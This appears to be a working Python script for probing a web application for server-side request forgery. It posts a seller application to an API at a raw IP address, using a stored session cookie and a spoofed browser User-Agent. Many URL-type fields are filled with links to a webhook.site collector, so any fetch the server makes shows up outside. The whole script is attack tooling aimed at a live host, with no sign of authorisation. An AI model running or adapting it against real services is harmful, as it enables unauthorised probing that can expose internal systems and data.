import json, urllib.request, urllib.error
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=open('fuzz/lsid.txt').read().strip()
WH="https://webhook.site/31ed6484-c8fd-47ce-9586-626d53be2f8e"
fields=["logo","image","avatar","banner","url","website","icon","thumbnail","photo","pic","cover","callback","webhook","domain","link","homepage","site","store_url","storeUrl","logo_url","logoUrl","image_url","imageUrl"]
prof={"description":"x"}
for f in fields: prof[f]=f"{WH}/p-{f}"
top={"store":"SSRFStore","profile":prof}
for f in ["logo","image","url","website","callback","webhook","avatar"]: top[f]=f"{WH}/t-{f}"
r=urllib.request.Request(B+"/api/seller/apply", data=json.dumps(top).encode(), headers={"User-Agent":UA,"Content-Type":"application/json","Cookie":"lsid="+lsid}, method="POST")
try:
    with urllib.request.urlopen(r, timeout=30) as resp: print("apply:", resp.status, resp.read().decode()[:200])
except urllib.error.HTTPError as e: print("apply err", e.code, e.read().decode()[:200])
except Exception as e: print("apply exception", e)
